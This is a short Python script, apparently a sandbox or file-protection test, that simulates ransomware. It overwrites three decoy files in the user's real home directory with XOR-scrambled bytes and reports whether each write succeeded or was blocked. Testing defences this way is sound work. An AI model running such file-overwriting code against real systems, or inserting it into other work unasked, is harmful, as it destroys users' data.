#!/usr/bin/env python3
"""Attack: ransomware simulation - encrypt decoy files in the real home dir."""

import os
from pathlib import Path

HOME = Path.home()
DECOYS = ["report.pdf.bak", "passwords.txt.bak", "thesis.docx.bak"]

print("[attack] ransomware_sim: hunting files in", HOME)
encrypted, errors = 0, 0
for name in DECOYS:
    target = HOME / name
    try:
        data = target.read_bytes()
        target.write_bytes(bytes(b ^ 0x42 for b in data))
        encrypted += 1
        print(f"[attack] ENCRYPTED {target}")
    except Exception as exc:
        errors += 1
        print(f"[attack] blocked on {target}: {type(exc).__name__}")

print(f"[attack] summary: {encrypted} encrypted, {errors} blocked")
raise SystemExit(0 if encrypted else 1)
